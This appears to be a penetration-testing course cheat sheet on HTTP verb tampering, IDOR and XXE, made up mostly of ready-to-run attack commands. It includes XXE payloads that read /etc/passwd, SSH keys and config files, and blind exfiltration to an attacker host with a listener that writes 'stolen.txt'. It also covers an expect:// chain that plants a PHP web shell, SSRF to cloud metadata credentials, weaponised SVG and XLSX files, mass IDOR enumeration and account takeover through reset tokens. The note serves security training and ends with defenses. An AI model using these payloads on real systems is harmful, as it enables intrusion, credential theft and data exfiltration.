# Web Attacks

#WebAttacks #IDOR #XXE #HTTPVerbTampering #WebAppAttacks


## What is this?

Three core web attack classes: HTTP Verb Tampering, IDOR, and XXE. Use alongside Burp for intercepting and manipulating requests. Pairs with [[Class notes/HTB Academy/CPTS v2 (claude)/SQL Injection|SQL Injection]], [[Class notes/HTB Academy/CPTS v2 (claude)/File Inclusion|File Inclusion]], [[Techniques/CORS Misconfiguration|CORS Misconfiguration]], [[Techniques/CSRF Attacks|CSRF Attacks]]. Vuln-class write-ups: [[Sr Tester Role/Topics/IDOR|IDOR]], [[Sr Tester Role/Topics/API Broken Object Level Authorization|API BOLA]], [[Sr Tester Role/Topics/XXE|XXE]].

> [!note] Protocol reference — XML structure, DTDs and the entity mechanism XXE abuses, and *why* parsers resolve them: [[Standards & Protocols/XML|XML]]. XXE inside signed SSO assertions: [[Techniques/OAuth-OIDC-SAML|OAuth-OIDC-SAML]].


---

## Tools

| Tool | Purpose |
|---|---|
| [[Tools/Web/Burpsuite\|Burp Suite]] | Intercept and replay requests, modify verbs, test IDOR IDs, inject XXE payloads |
| [[Tools/File Transfer/cURL\|curl]] | Verb tampering (`-X`), IDOR probing, XXE payload delivery |
| [[Tools/Scanning/ffuf\|ffuf]] | IDOR enumeration — fuzz numeric/UUID object references |
| [[Tools/Payloads & Shells/XXEinjector\|XXEinjector]] | Automated XXE exploitation — file read, directory listing, OOB |
| Autorize (BApp) | Replays every request as a low-priv and an unauthenticated user — IDOR / access-control coverage at scale |
| `guidtool` | Inspect UUIDv1s and forge candidates for a creation-time window |

---

## HTTP Verb Tampering

Web servers and apps may handle HTTP methods inconsistently — auth/filter logic applied to `POST` may not apply to `GET`, `PUT`, `HEAD`, `PATCH`, `DELETE`, `OPTIONS`, etc.

### Auth Bypass

```bash
# Original request requires auth on POST
curl -s -X POST http://<target>/admin/delete.php -d "id=1"
# → 401 Unauthorized

# Try alternate verbs
curl -s -X GET "http://<target>/admin/delete.php?id=1"
curl -s -I http://<target>/admin/delete.php        # HEAD: use -I, never -X HEAD (see warning below)
curl -s -X PUT http://<target>/admin/delete.php
curl -s -X DELETE "http://<target>/admin/delete.php?id=1"
curl -s -X OPTIONS http://<target>/admin/delete.php -v   # check allowed methods

# X-HTTP-Method-Override header (bypass middleware/proxy restrictions)
curl -s -X POST http://<target>/admin/delete.php -H "X-HTTP-Method-Override: DELETE" -d "id=1"

curl -s -X POST http://<target>/api/user/1 -H "X-HTTP-Method: PUT" -d '{"role":"admin"}'
```

### Security Filter Bypass

WAF/code may sanitize `POST` body but ignore other verbs:

```bash
# Test SQLi via verb tamper — if POST is filtered but GET is not
# -G + --data-urlencode: a raw space in the URL makes curl exit 3 and send NOTHING
curl -s -G --data-urlencode "q=1' OR '1'='1" "http://<target>/search.php"

# If app checks verb in code:
# if ($_SERVER['REQUEST_METHOD'] == 'POST') { sanitize($_POST['input']); }
# GET request bypasses the sanitization block entirely

# Fuzz verbs — shell loop, NOT ffuf (see warning)
while read -r verb; do
  [ "$verb" = HEAD ] && m=(-I) || m=(-X "$verb")      # -X HEAD waits for a body that never comes
  printf '%-8s %s\n' "$verb" \
    "$(curl -s -m 5 -o /dev/null -w '%{http_code} %{size_download}b' "${m[@]}" "http://<target>/admin.php")"
done < /usr/share/seclists/Fuzzing/http-request-methods.txt
```

> [!warning]
> `ffuf -X FUZZ` does **not** fuzz methods. ffuf only substitutes the `FUZZ` keyword in the URL (`-u`), headers (`-H`), and POST data (`-d`) — in the `-X` position it sends a literal method named `FUZZ` on every request. You get responses back and it looks like it worked, but nothing was tested. Use the loop above, or Burp Intruder with the verb as the payload position.
>
> **`curl -X HEAD` is also a trap:** curl still waits for the body that `Content-Length` promises, so it either hangs until timeout (keep-alive servers) or exits `18` (partial transfer). Lab-checked. Use `curl -I` for HEAD.

### Burp Suite

1. Intercept request → right-click → **Change request method**
2. Or manually edit the verb in Repeater
3. Check response codes: `200`/`302` = bypassed, `405` = method not allowed, `401`/`403` = still blocked

---

## IDOR (Insecure Direct Object References)

App exposes object references (IDs, filenames, hashes) in user-controlled input without validating ownership server-side.

### Identification

```bash
# Simple numeric ID — change to another user's
curl -s "http://<target>/profile.php?id=2"      # your account
curl -s "http://<target>/profile.php?id=1"      # try admin
curl -s "http://<target>/profile.php?id=100"    # other users

# File-based IDOR
curl -s "http://<target>/download.php?file=invoice_1001.pdf"
curl -s "http://<target>/download.php?file=invoice_1000.pdf"   # another user

# Hidden in POST body — intercept with Burp
# {"uid": 5, "action": "view_profile"}
# change uid to 1 → admin

# IDOR in API endpoints
curl -s "http://<target>/api/v1/users/5/profile"
curl -s "http://<target>/api/v1/users/1/profile"   # admin
```

### Encoded / Hashed Parameters

```bash
# Base64 encoded IDs
echo -n "5" | base64        # NQ==
echo -n "NQ==" | base64 -d  # 5
# Change to target ID, re-encode
echo -n "1" | base64        # MQ==
curl -s "http://<target>/profile.php?id=MQ=="

# MD5 hashed IDs — crack or enumerate
echo -n "1" | md5sum        # c4ca4238a0b923820dcc509a6f75849b
echo -n "2" | md5sum        # c81e728d9d4c2f636f067f89cc14862c
# Enumerate 1-20:
for i in $(seq 1 20); do
  hash=$(echo -n "$i" | md5sum | awk '{print $1}')
  echo "$i → $hash"
done

# Combined b64 + md5 (as in HTB example)
for i in $(seq 1 20); do
  hash=$(echo -n "$i" | base64 -w 0 | md5sum | tr -d ' -')
  curl -sOJ -X POST -d "contract=$hash" "http://<target>/download.php"
done
```

**Same loop on Windows / macOS** (each line prints `id  base64  md5(base64)`; bash and PowerShell outputs lab-matched):

| OS | One-liner |
|---|---|
| Linux | `for i in $(seq 1 20); do b=$(echo -n $i \| base64 -w0); echo "$i $b $(echo -n $b \| md5sum \| cut -d' ' -f1)"; done` |
| macOS | `for i in $(seq 1 20); do b=$(echo -n $i \| base64); echo "$i $b $(echo -n $b \| md5 -q)"; done` (BSD `base64` has no `-w`, `md5` replaces `md5sum`; untested here) |
| Windows (PowerShell) | `1..20 \| % { $b=[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("$_")); $h=-join([Security.Cryptography.MD5]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes($b)) \| % { $_.ToString('x2') }); "$_ $b $h" }` |

### GUID / UUID Parameters

UUIDs look random but may not be — v1 UUIDs are time-based and bruteforceable in a narrow timestamp window.

```bash
# Identify UUID version from structure
# v1: time-based — first segment encodes timestamp (can enumerate nearby time window)
# v4: random — brute force infeasible; look for other patterns instead

# If you see UUIDs, collect several from your own account actions and check for sequential patterns
# GET /api/invoice/3f2504e0-4f89-11d3-9a0c-0305e82c3301  ← v1 (time-based)
# GET /api/invoice/550e8400-e29b-41d4-a716-446655440000  ← v4 (random)

# UUIDv1 brute: forge candidates for a known creation window with guidtool (intruder-io).
# A v1 UUID = timestamp + clock-seq + node (MAC); only the timestamp varies per object.
pipx install git+https://github.com/intruder-io/guidtool
guidtool -i <sample-uuid>                 # version, embedded time, MAC, clock-seq — confirms v1
# -t = approx creation time (e.g. created_at, or when you triggered the reset email)
# -p = timestamp step in 100-ns units: count the trailing 0s of "UUID timestamp" from -i
#      across a few samples → 1 followed by that many 0s (default 10000 = 1 ms)
# -r = ± seconds around -t (default 1)
guidtool -t '2026-07-21 14:30:00' -p 10000 -r 3 <sample-uuid> > candidates.txt
ffuf -w candidates.txt -u "http://<target>/reset?token=FUZZ" -mc 200

# If sequential integers underlie GUIDs, often the int is still accessible:
# GET /api/users/1 vs GET /api/users/550e8400-...
# Try integer IDs alongside GUIDs — app may accept both formats
```

> [!tip] Check `created_at` timestamps in responses — they expose the approximate time window for v1 UUID brute force. Also test if the app accepts integer IDs directly even when GUIDs are the primary reference.

### Mass IDOR Enumeration

```bash
# ffuf numeric ID enum
ffuf -w <(seq 1 500) -u "http://<target>/api/users/FUZZ" -mc 200 -v

# Burp Intruder: Sniper on the ID parameter, number payload 1-1000

# Script: dump all accessible objects
for i in $(seq 1 100); do
  resp=$(curl -s -b "session=<cookie>" "http://<target>/profile.php?id=$i")
  if ! echo "$resp" | grep -q "Access Denied\|Not Found\|Error"; then
    echo "[+] ID $i accessible"
    echo "$resp" >> idor_dump.txt
  fi
done

# Filter for content (skip empty/error responses)
for i in $(seq 1 100); do
  len=$(curl -so /dev/null -w "%{size_download}" -b "session=<cookie>" "http://<target>/api/invoice/$i")
  echo "$i: $len bytes"
done | grep -v ": 0 bytes\|: 45 bytes"   # filter empty/error size
```

### IDOR in APIs

```bash
# Information disclosure — read another user
curl -s -H "Authorization: Bearer <token>" "http://<target>/api/profile/2"

# Insecure function call — modify another user
curl -s -X PUT -H "Authorization: Bearer <token>" -H "Content-Type: application/json" -d '{"role":"admin","uid":2}' "http://<target>/api/profile/2"

# IDOR on delete
curl -s -X DELETE -H "Authorization: Bearer <token>" "http://<target>/api/users/2"

# Check if role field is user-controlled (in cookies/JWT/JSON)
# Decode JWT payload (base64URL → translate -_ to +/ first):
echo "<jwt_payload>" | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool
# If role is in JWT and not signed properly → change role and re-encode
```

### IDOR Chain: Enum → Escalate

```bash
# Step 1: GET — enumerate user data (info disclosure)
curl -s -H "Cookie: session=<cookie>" "http://<target>/api/profile/1"
# Returns: {"uid":1,"uuid":"a5f38...","username":"admin","role":"web_admin"}

# Step 2: PUT — use leaked uuid to escalate role
curl -s -X PUT -H "Cookie: session=<cookie>" -H "Content-Type: application/json" -d '{"uid":1,"uuid":"a5f38...","role":"web_admin","username":"admin"}' "http://<target>/api/profile/<your-uid>"

# Step 3: POST — use new admin role to create user or exfil data
curl -s -X POST -H "Cookie: session=<cookie>" -H "Content-Type: application/json" -d '{"username":"attacker","password":"Pwn3d!","role":"web_admin"}' "http://<target>/api/users"
```

### Password-Reset Token IDOR + Verb Tamper (all three classes chained)

The CPTS Web Attacks skills-assessment shape, and a very common real-world one: the reset flow is protected, but its *inputs* leak.

```bash
# 1. IDOR in a cookie/API: your uid is 74; Intruder over uid finds the admin (52)
curl -s -b "PHPSESSID=<you>; uid=74" "http://<target>/api.php/user/52"
# 2. A second IDOR hands out the admin's reset token
curl -s -b "PHPSESSID=<you>; uid=74" "http://<target>/api.php/token/52"     # → {"token":"e51a85fa-17ac-11ec-…"}
# 3. POST reset for uid 52 → "Access denied"; the same parameters over GET aren't checked
curl -s -b "PHPSESSID=<you>; uid=74" "http://<target>/reset.php?uid=52&token=<token>&password=<new>"
# 4. Log in as admin → new features; one posts XML (e.g. "add event") → XXE in a reflected field
```

> [!tip] The token here is a **UUIDv1** (`…-11ec-…`; the third group starting `1` = version 1). Even without step 2's leak it would be forgeable with `guidtool` from your own reset token and the time you triggered the admin's reset (see GUID section above).

### Testing Authorization at Scale: Autorize

Manual ID swapping finds the bug you guessed. **Autorize** (BApp Store, Community + Pro) checks every request you make.

1. **Prerequisite:** Autorize is Jython. Set the Jython standalone JAR under Burp's Python environment setting (Settings → Extensions), then install Autorize from the BApp Store.
2. **Autorize tab → Configuration:** paste the **low-privileged** user's `Cookie:` or `Authorization:` header. It replaces the header if present, adds it if not. Leave **Check unauthenticated** on.
3. Click **"Intercept is off"** to turn it on, then browse the app as the **high-privileged** user (admin, or user A).
4. Every request is replayed as the low-priv user and with no credentials. The table compares lengths and marks each one **Bypassed!** (red), **Enforced!** (green) or **Is enforced???** (yellow, needs a detector).
5. For yellow rows, add an **Enforcement Detector** (a denial string such as `Access denied`, a regex, a status/header or a length) so it can decide.

> [!tip] Use two users of the **same** role (A and B) to find horizontal IDOR, and admin vs user to find vertical/function-level gaps. Turn on **Intercept requests from Repeater** to have hand-crafted requests checked too. Set the interception filter to Burp scope so static assets and third parties don't flood it.

### When the Obvious ID Swap Is Blocked

The server sometimes checks only the *usual* shape of the reference. Try these variations (each is a common real-world miss; test, don't assume):

| Try | Example |
|---|---|
| Parameter pollution | `?id=74&id=52` · body `id=74&id=52` (frameworks differ on first vs last wins) |
| JSON type/shape changes | `{"id":52}` → `{"id":"52"}`, `{"id":[52]}`, `{"id":{"id":52}}`, `{"id":74,"id":52}` |
| Another API version or alias route | `/api/v2/users/52` blocked → `/api/v1/users/52`, `/api/users/52.json`, `/api/users/52/` |
| Method/verb | `GET /users/52` blocked → `POST`/`PUT` with `X-HTTP-Method-Override: GET` (verb tampering above) |
| Reference in another place | Same ID in a header (`X-User-Id`), cookie, or a nested object in a bulk/export endpoint |
| Wildcards / lists | `/users/*`, `?ids=74,52`, GraphQL batch queries (see [[Class notes/HTB Academy/CWES Claude/Intro to GraphQL\|GraphQL]]) |

---

## XXE (XML External Entity) Injection

XML parsers that process user-supplied XML may resolve external entities — enabling file read, SSRF, or OOB exfiltration.

### Identify XML Input

```bash
# Change Content-Type and send XML body
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><root><name>test</name></root>'

# Also test JSON endpoints — some accept both
# Check: Content-Type: application/json → application/xml
# Or intercept a form and manually change body format
```

### Local File Disclosure

```bash
# /etc/passwd read — inject into a displayed field
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><name>&xxe;</name></root>'

# Windows targets
# file:///c:/windows/win.ini
# file:///c:/inetpub/wwwroot/web.config

# PHP source via php://filter
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>
<root><name>&xxe;</name></root>'
# Decode response: echo "<b64>" | base64 -d

# Read /etc/hosts, /etc/shadow, SSH keys, app config files
# file:///home/<user>/.ssh/id_rsa
# file:///var/www/html/config.php
# file:///proc/net/fib_trie  (internal IPs)
```

### XXE → RCE via PHP `expect://` (rare, but check)

If the PHP **`expect`** extension is loaded, the `expect://` wrapper runs a command, so an entity becomes code execution. It's rarely installed, so treat it as a quick check, not a plan. Spaces and `|`, `>`, `{` break the URI or the XML, so use `$IFS` and keep the command simple: **fetch a shell, don't pipe one.**

```bash
# 1. Serve a web shell (port per your 8001+ convention)
echo '<?php system($_REQUEST["cmd"]); ?>' > shell.php && python3 -m http.server 8001
# 2. Make the target fetch it into its web root ($IFS = space; single quotes survive)
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" --data-binary @- <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY x SYSTEM "expect://curl$IFS-O$IFS'<attacker-ip>:8001/shell.php'">]>
<root><name>&x;</name></root>
EOF
# 3. Use it
curl -s "http://<target>/shell.php?cmd=id"
```

> [!note] No output and no file? `expect` isn't loaded (the usual case). Fall back to reading config/credentials and reusing them elsewhere. Module technique; not lab-reproduced here (needs PHP built with `expect`).

### CDATA Wrap (Bypass XML Special Chars)

When file content contains `<` or `>` (PHP/HTML source, XML configs) that would break XML parsing. **It does not help with `&` or `%`**: both still fail inside the joined entity (lab-checked in libxml2 and Java). For those files use `php://filter` base64 (PHP) or the error-based / OOB methods below:

```bash
# Host xxe.dtd on attacker HTTP server:
# Content of xxe.dtd:
cat > xxe.dtd << 'EOF'
<!ENTITY % begin "<![CDATA[">
<!ENTITY % file SYSTEM "file:///var/www/html/config.php">
<!ENTITY % end "]]>">
<!ENTITY % xxe "<!ENTITY joined '%begin;%file;%end;'>">
EOF

# Start server: python3 -m http.server 8000

# Send to target:
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://<attacker-ip>:8000/xxe.dtd">
  %remote;
  %xxe;
]>
<root><name>&joined;</name></root>'
```

### Error-Based XXE

When output is not reflected but errors are shown:

```bash
# xxe.dtd for error-based:
cat > xxe.dtd << 'EOF'
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % error "<!ENTITY &#x25; oob SYSTEM 'file:///NONEXISTENT/%file;'>">
EOF

# Request:
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://<attacker-ip>:8000/xxe.dtd">
  %remote;
  %error;
  %oob;
]>
<root><name>test</name></root>'
# File contents appear in error message: "file not found: /NONEXISTENT/<passwd contents>"
```

**No outbound allowed? Reuse a DTD already on the target.** When the parser blocks external HTTP (can't fetch your `xxe.dtd`) but the app is otherwise vulnerable, reference a DTD file that already ships on the box and **redefine one of its parameter entities** to run the error-based exfil entirely locally — no attacker server needed:

```bash
# Linux target (GNOME/yelp present on many): /usr/share/yelp/dtd/docbookx.dtd defines %ISOamso;
# Windows target: C:\Windows\System32\wbem\xml\cim20.dtd defines %SuperClass;
# EVERY % inside the redefined entity must be written &#x25; — a raw %file; there is
# expanded too early and the parse dies ("Entity 'file' not defined").
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" --data-binary @- <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///NONEXISTENT/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
<root><name>test</name></root>
EOF
# Find a candidate DTD + its overridable entity with: locate .dtd  (Linux) — see the
# GracefulSecurity / PayloadsAllTheThings "existing DTD files" list for known-good ones.
```

> [!warning] **Parser-dependent.** Lab-checked 2026-12-18: Java's built-in parser (JDK 25) leaks the file in the error (`/NONEXISTENT/<contents> (No such file or directory)`). **libxml2 2.15** (PHP, Python lxml, xmllint) refuses with `PEReferences forbidden in internal subset`. Older libxml2 builds have accepted it. On a modern PHP target, prefer reflected / `php://filter` / external-DTD error-based. XXEinjector's `--localdtd` mode automates this payload.

### XInclude — When You Can't Control the DOCTYPE

If the app embeds your input *inside* its own XML document, you never get to declare a `<!DOCTYPE>` — so classic entity XXE is off the table. `XInclude` works from a single element instead.

```bash
# The app takes a plain parameter and drops it into server-side XML.
# No DOCTYPE needed — just the xi namespace on the element you control.
curl -s -X POST "http://<target>/submit" \
  -d 'name=<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>'
```

```xml
<!-- parse="text" is required for non-XML files — without it the parser tries
     to parse /etc/passwd AS XML and fails -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>

<!-- SSRF variant -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="http://169.254.169.254/latest/meta-data/"/>
</foo>
```

> [!tip]
> Reach for XInclude whenever the request body isn't XML but you suspect the value lands in XML server-side — SOAP backends, report generators, and XML-based document pipelines all qualify. XInclude is **off by default** in every common parser: Java's `DocumentBuilderFactory` resolved nothing until `setXIncludeAware(true)`, and libxml2 only with `XML_PARSE_XINCLUDE` / PHP `$doc->xinclude()` (lab-checked). So it lands only where the app turned it on, typically document and report pipelines. When it is on, it works even with DTDs disabled.

---

### Blind OOB Exfiltration

When nothing is reflected and no errors shown. The flow is four hops and easy to get lost in:

```mermaid
sequenceDiagram
    autonumber
    participant A as Attacker
    participant T as Target XML parser
    participant S as Attacker HTTP server
    A->>T: POST XML with external DTD ref
    T->>S: GET /xxe.dtd
    S-->>T: DTD defining %file and %oob
    Note over T: parser reads the local file<br/>and builds the callback URL
    T->>S: GET /?data=base64(file)
    S-->>A: logged - decode to recover the file
```

```bash
# xxe.dtd — base64 encode file and exfil via HTTP GET:
cat > xxe.dtd << 'EOF'
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://<attacker-ip>:8000/?data=%file;'>">
EOF

# Simple PHP listener to catch data:
cat > index.php << 'EOF'
<?php
if(isset($_GET['data'])){
    $decoded = base64_decode($_GET['data']);
    file_put_contents('stolen.txt', $decoded . "\n", FILE_APPEND);
    error_log($decoded);
}
?>
EOF
php -S 0.0.0.0:8000

# Request:
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://<attacker-ip>:8000/xxe.dtd">
  %remote;
  %oob;
]>
<root><name>&content;</name></root>'

# Python alternative listener (no PHP needed):
python3 -c "
import http.server, base64, urllib.parse
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        if 'data' in q:
            print(base64.b64decode(q['data'][0]).decode())
        self.send_response(200); self.end_headers()
    def log_message(self, *a): pass
http.server.HTTPServer(('0.0.0.0', 8000), H).serve_forever()
"
```

### Java Targets: Directory Listing, and Why OOB Loses Lines

Java's parser behaves differently from PHP/libxml2 in two ways that change the plan (both lab-checked on JDK 25):

- **`file://` on a directory returns its listing.** `<!ENTITY x SYSTEM "file:///var/www/">` reflects the entries, one per line (libxml2 just errors "Is a directory"). That's how you map a Java box without guessing filenames; XXEinjector's `--path=/dir` automates it.
- **Out-of-band exfil only carries single-line files.** Building `http://<you>/?data=%file;` from a multi-line file fails with `Illegal character in URL` and **nothing is sent**. `ftp://` fails the same way on a current JDK; FTP-based OOB (XXEinjector's default) only helps on older JDKs. Single-line files (`/etc/hostname`, tokens, keys you've already located) still go out.
- **Error-based gets the whole file on both stacks:** the external-DTD error method above returned all lines (`/NONEXISTENT/line1 | line2 | line3`) in Java *and* libxml2. If errors are shown, prefer it for multi-line files.

```xml
<!-- Java directory listing (reflected) -->
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///opt/app/">]>
<r><name>&x;</name></r>
```

### SSRF via XXE

```bash
# Internal port scan via XXE SSRF
# Compare size + time per port, then look for the outliers. Don't grep -v the errors:
# grep -v succeeds whenever ANY line survives, so every port would print "open".
for port in 22 80 443 3306 6379 8080 8443; do
  printf '%-5s ' "$port"
  curl -s -o /dev/null -w '%{http_code} %{size_download}b %{time_total}s\n' -X POST "http://<target>/submit" \
    -H "Content-Type: application/xml" \
    -d "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY ssrf SYSTEM \"http://127.0.0.1:$port/\">]><root><name>&ssrf;</name></root>"
done

# Cloud metadata via XXE
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" -d '<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY meta SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root><name>&meta;</name></root>'
# IMDSv1 only: IMDSv2 needs a PUT for a session token + a header on every read,
# and an entity fetch can only send a plain GET. "401" from 169.254.169.254 = IMDSv2 enforced.
```

### XXE via SVG Upload

If the app accepts SVG uploads and renders/serves them server-side, the XML parser may process entities.

```xml
<!-- evil.svg — upload via normal file upload endpoint -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="500">
  <text y="20">&xxe;</text>
</svg>
```

```bash
# Upload and then GET the served SVG URL — file contents appear in the SVG text element
# If inline SVG is rendered in HTML, look in page source not rendered output
# Also works for SSRF:
# <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
```

### XXE via XLSX / DOCX

Office files are ZIP archives containing XML — injecting XXE into the embedded XML files triggers parsing server-side (e.g., import functions, document processors).

```bash
# Unpack the Office file
cp document.xlsx /tmp/xxe_work/document.xlsx
cd /tmp/xxe_work && unzip document.xlsx -d extracted/

# For XLSX — edit xl/sharedStrings.xml or [Content_Types].xml
# For DOCX — edit word/document.xml

# Add XXE declaration before the root element in target XML file:
# <?xml version="1.0" encoding="UTF-8"?>
# <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
# Then reference &xxe; inside a text node in the file

# Example patch to xl/sharedStrings.xml:
sed -i 's/<?xml version="1.0" encoding="UTF-8" standalone="yes"?>/<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:\/\/\/etc\/passwd">]>/' extracted/xl/sharedStrings.xml
# Then add &xxe; to a <t> element

# Repack
cd extracted && zip -r ../evil.xlsx . && cd ..

# Upload evil.xlsx to the import/upload endpoint
```

> [!note] This works against document parsers (LibreOffice, Apache POI, Excel online) — common in import features, report generators, and file conversion endpoints.

### Blind XXE — DNS Confirmation

When HTTP egress is blocked but DNS is available, use DNS-based OOB to confirm blind XXE execution.

```bash
# xxe.dtd — DNS callback (confirms XXE fires, no data exfil needed)
cat > xxe.dtd << 'EOF'
<!ENTITY % xxe SYSTEM "http://BURP_COLLABORATOR_OR_INTERACTSH_HOST/">
%xxe;
EOF

# Or inline confirmation (triggers DNS lookup on collaborator domain)
curl -s -X POST "http://<target>/submit" -H "Content-Type: application/xml" -d '<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % oob SYSTEM "http://<interactsh-host>/">
  %oob;
]>
<r>test</r>'

# Start interactsh for DNS/HTTP capture:
interactsh-client
# Or use Burp Collaborator (Pro): the Collaborator tab → Copy to clipboard
```

> [!tip] DNS OOB works even when firewalls block HTTP/S to external hosts. If only DNS resolves out, `SYSTEM "http://..."` still triggers a DNS lookup for the hostname even if the TCP connection is dropped.

### XXEinjector (Automation)

```bash
# Clone and use XXEinjector
git clone https://github.com/enjoiz/XXEinjector
cd XXEinjector

# Save the request (from Burp) and put XXEINJECT where the WHOLE DTD should go —
# XXEinjector writes the <!DOCTYPE …> there itself; don't wrap it in your own entity:
# POST /submit HTTP/1.1
# Host: <target>
# Content-Type: application/xml
#
# <?xml version="1.0"?>
# XXEINJECT
# <root><name>test</name></root>

# Read one file (PHP target: base64 via php://filter survives any content)
ruby XXEinjector.rb --host=<attacker-ip> --httpport=8000 --file=request.txt --path=/etc/passwd --oob=http --phpfilter

# Enumerate a directory: just point --path at it. Default OOB is FTP, which works on any
# stack; HTTP directory listing only works on Java < 1.7.
ruby XXEinjector.rb --host=<attacker-ip> --file=request.txt --path=/etc

# Brute force file paths
ruby XXEinjector.rb --host=<attacker-ip> --httpport=8000 --file=request.txt --brute=/usr/share/seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt
```

---

## Attack Matrix

| Technique | What to Look For | Impact |
|-----------|-----------------|--------|
| Verb Tampering | Auth on POST only, filters on one verb | Auth bypass, filter bypass |
| IDOR numeric | `?id=`, `?uid=`, URL path `/users/5` | Data disclosure, account takeover |
| IDOR hashed | b64/md5 params in URL or body | Same — enumerate decoded values |
| IDOR API | REST endpoints with resource IDs | Privesc via role field manipulation |
| XXE reflected | XML input with visible output field | File read, SSRF |
| XXE blind | XML input, no output | OOB exfil via DNS/HTTP |
| XXE error | XML input, errors shown | File read in error message |
| XXE local DTD | Errors shown, no outbound | File read via a DTD already on the box (Java; not current libxml2) |
| XXE `expect://` | PHP with `expect` loaded | RCE (rare) |
| XInclude | Value lands in server-side XML, no DOCTYPE control | File read / SSRF where XInclude is enabled |
| IDOR + reset flow | Reset token or uid exposed by API/cookie | Account takeover |

---

## Prevention (Know the Defenses)

| Class | Control | Residual gap |
|---|---|---|
| **Verb tampering** | Deny-by-default method allowlist per route | Framework-level config (`<Limit GET POST>` in Apache, `http-method` in `web.xml`) is the classic footgun — it constrains *only* the listed verbs and silently permits the rest |
| **Verb tampering** | Reject `X-HTTP-Method-Override` at the edge | Middleware often honours it before your auth layer ever runs |
| **IDOR** | Authorize **the object**, not the route | The single real fix. Session says who you are; the query must confirm you own *this* row |
| **IDOR** | Unpredictable identifiers (UUIDv4) | Obscurity, not authorization. v1 UUIDs are time-based and brutable; many apps still accept the integer ID alongside the GUID |
| **IDOR** | Indirect reference maps (per-session handles) | Works, but rarely applied to every endpoint — check bulk/export/report routes |
| **XXE** | Disable DTDs entirely (`disallow-doctype-decl`) | The complete fix. Anything narrower leaves gaps |
| **XXE** | Disable external entities only | Blocks classic XXE but **not XInclude**, and not billion-laughs DoS |
| **XXE** | Disable XInclude (`setXIncludeAware(false)`) | Needed *in addition* — the two settings are independent |
| **XXE** | Egress filtering | Blocks HTTP OOB, not DNS. And not error-based or reflected file read |

> [!warning]
> The two XXE settings are independent, which is the most common remediation miss: an app that disabled external entities but left XInclude enabled is still exploitable via the section above. Retest both.

---

## Quick Reference

```bash
# Verb tamper — try all methods
for verb in GET POST PUT DELETE PATCH HEAD OPTIONS; do
  echo -n "$verb: "
  curl -s -o /dev/null -w "%{http_code}" -X $verb "http://<target>/admin.php"
  echo
done

# IDOR — numeric enum
for i in $(seq 1 50); do
  code=$(curl -so /dev/null -w "%{http_code}" -b "session=<c>" "http://<target>/api/user/$i")
  [ "$code" = "200" ] && echo "[+] $i"
done

# XXE — quick file read test
curl -s -X POST "http://<target>/endpoint" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'

# XXE — SSRF to metadata
curl -s -X POST "http://<target>/endpoint" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]><r>&x;</r>'
```

---

*Created: 2026-03-04*
*Updated: 2026-12-18*
*Model: claude-opus-5-5*
